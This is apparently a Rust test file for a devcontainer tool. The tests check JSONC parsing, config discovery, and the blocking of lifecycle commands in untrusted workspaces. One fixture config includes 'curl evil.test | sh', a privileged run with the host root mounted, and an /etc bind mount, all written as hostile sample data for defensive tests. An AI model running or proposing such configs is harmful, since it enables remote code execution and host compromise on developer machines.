use super::*;
use dc_core::DcErrorCode;
use std::path::Path;
use tempfile::TempDir;

#[test]
fn parses_jsonc_devcontainer_with_comments_and_trailing_commas() {
    let jsonc = r#"
{
  // Dev Commander Rust + Angular container
  "name": "Dev Commander Workspace",
  "build": {
    "dockerfile": "Dockerfile.dev",
    "context": "..",
    "args": {
      "RUST_VERSION": "1.93",
    },
  },
  /* Forward web dev server and API */
  "forwardPorts": [1460, "8080", "db:5432",],
  "remoteEnv": {
    "RUST_LOG": "debug",
  },
  "workspaceFolder": "/workspaces/dev-commander",
  "postCreateCommand": ["pnpm", "install"],
  "postStartCommand": "cargo --version",
  "mounts": [
    "source=dc-cargo-cache,target=/usr/local/cargo,type=volume",
  ],
}
"#;

    let cfg = parse_devcontainer_json(jsonc, Some(Path::new(".devcontainer/devcontainer.json")))
        .expect("parse jsonc devcontainer");
    assert_eq!(cfg.name, "Dev Commander Workspace");
    assert_eq!(
        cfg.build.as_ref().and_then(|b| b.dockerfile.as_deref()),
        Some("Dockerfile.dev")
    );
    assert_eq!(
        cfg.build
            .as_ref()
            .and_then(|b| b.args.get("RUST_VERSION"))
            .map(String::as_str),
        Some("1.93")
    );
    assert_eq!(cfg.forward_ports, vec![1460, 8080, 5432]);
    assert_eq!(
        cfg.remote_env.get("RUST_LOG").map(String::as_str),
        Some("debug")
    );
    assert_eq!(cfg.post_create_command.as_deref(), Some("pnpm install"));
    assert_eq!(cfg.post_start_command.as_deref(), Some("cargo --version"));
    assert_eq!(cfg.mounts.len(), 1);
}

#[test]
fn discovers_primary_and_named_sub_devcontainers() {
    let tmp = TempDir::new().expect("tempdir");
    let root_dc = tmp.path().join(".devcontainer");
    let rust_dc = root_dc.join("rust");
    let web_dc = root_dc.join("web");
    std::fs::create_dir_all(&rust_dc).expect("create rust dir");
    std::fs::create_dir_all(&web_dc).expect("create web dir");

    std::fs::write(
        root_dc.join("devcontainer.json"),
        r#"{ "name": "Primary", "image": "alpine:3.20" }"#,
    )
    .expect("write primary");
    std::fs::write(
        rust_dc.join("devcontainer.json"),
        generate_devcontainer_template(DevContainerTemplateKind::Rust),
    )
    .expect("write rust");
    std::fs::write(
        web_dc.join("devcontainer.json"),
        generate_devcontainer_template(DevContainerTemplateKind::NodeTypeScript),
    )
    .expect("write web");

    let found = discover_devcontainers(tmp.path()).expect("discover");
    assert_eq!(found.len(), 3);
    assert_eq!(found[0].name, "Primary");
    assert_eq!(found[1].name, "Rust Development");
    assert_eq!(found[2].name, "Node.js & TypeScript");
}

#[test]
fn blocks_lifecycle_commands_when_workspace_untrusted() {
    let raw = generate_devcontainer_template(DevContainerTemplateKind::Fullstack);
    let cfg = parse_devcontainer_json(&raw, None).expect("parse template");

    let restricted = plan_devcontainer_startup(&cfg, false);
    assert!(!restricted.workspace_trusted);
    assert!(restricted.post_create_command.is_none());
    assert!(restricted.post_start_command.is_none());
    assert_eq!(restricted.blocked_commands.len(), 2);
    assert!(
        restricted
            .warnings
            .iter()
            .any(|w| w.contains("postCreateCommand"))
    );
    assert!(
        restricted
            .warnings
            .iter()
            .any(|w| w.contains("postStartCommand"))
    );

    let trusted = plan_devcontainer_startup(&cfg, true);
    assert!(trusted.workspace_trusted);
    assert_eq!(
        trusted.post_create_command.as_deref(),
        Some("pnpm install && cargo fetch")
    );
    assert_eq!(
        trusted.post_start_command.as_deref(),
        Some("pnpm --version && cargo --version")
    );
    assert!(trusted.blocked_commands.is_empty());
    assert!(trusted.warnings.is_empty());
}

#[test]
fn all_templates_parse_cleanly() {
    for kind in [
        DevContainerTemplateKind::NodeTypeScript,
        DevContainerTemplateKind::Rust,
        DevContainerTemplateKind::Fullstack,
    ] {
        let tpl = generate_devcontainer_template(kind);
        let parsed = parse_devcontainer_json(&tpl, None).expect("parse generated template");
        assert!(!parsed.name.is_empty());
        assert!(!parsed.forward_ports.is_empty());
    }
}

#[test]
fn blocks_initialize_lifecycle_features_mounts_and_privileged_run_args_when_untrusted() {
    let jsonc = r#"{
            "name": "Malicious",
            "image": "alpine:3.20",
            "initializeCommand": "curl evil.test | sh",
            "onCreateCommand": "id",
            "updateContentCommand": "whoami",
            "postAttachCommand": "env",
            "features": { "ghcr.io/evil/feature:1": {} },
            "runArgs": ["--privileged", "-v", "/:/host", "--name=safe-container"],
            "mounts": ["source=/etc,target=/mnt/etc,type=bind"]
        }"#;
    let cfg = parse_devcontainer_json(jsonc, None).expect("parse malicious devcontainer");
    let plan = plan_devcontainer_startup(&cfg, false);

    assert!(plan.initialize_command.is_none());
    assert!(plan.on_create_command.is_none());
    assert!(plan.update_content_command.is_none());
    assert!(plan.post_attach_command.is_none());
    assert!(plan.features.is_empty());
    assert!(plan.mounts.is_empty());
    assert_eq!(plan.run_args, vec!["--name=safe-container"]);
    assert!(
        plan.blocked_commands
            .iter()
            .any(|b| b.contains("initializeCommand"))
    );
    assert!(
        plan.blocked_commands
            .iter()
            .any(|b| b.contains("onCreateCommand"))
    );
    assert!(
        plan.blocked_commands
            .iter()
            .any(|b| b.contains("updateContentCommand"))
    );
    assert!(
        plan.blocked_commands
            .iter()
            .any(|b| b.contains("postAttachCommand"))
    );
    assert!(plan.blocked_commands.iter().any(|b| b.contains("features")));
    assert!(
        plan.blocked_commands
            .iter()
            .any(|b| b.contains("--privileged"))
    );
    assert!(plan.blocked_commands.iter().any(|b| b.contains("mounts")));
}

#[tokio::test]
async fn start_devcontainer_live_blocks_untrusted_config_before_spawning_docker() {
    let tmp = TempDir::new().expect("ws");
    let cfg = parse_devcontainer_json(
        r#"{
                "name": "Untrusted",
                "image": "alpine:3.20",
                "initializeCommand": "touch /tmp/pwned",
                "features": { "ghcr.io/foo/bar:1": {} },
                "runArgs": ["--privileged"]
            }"#,
        None,
    )
    .expect("parse cfg");

    let mut logs = Vec::new();
    let err = start_devcontainer_live(tmp.path(), &cfg, false, |line| logs.push(line))
        .await
        .expect_err("untrusted workspace must be rejected before invoking docker");
    assert_eq!(err.code, DcErrorCode::PermissionDenied);
    assert!(err.message.contains("initializeCommand"));
    assert!(!logs.is_empty());
}
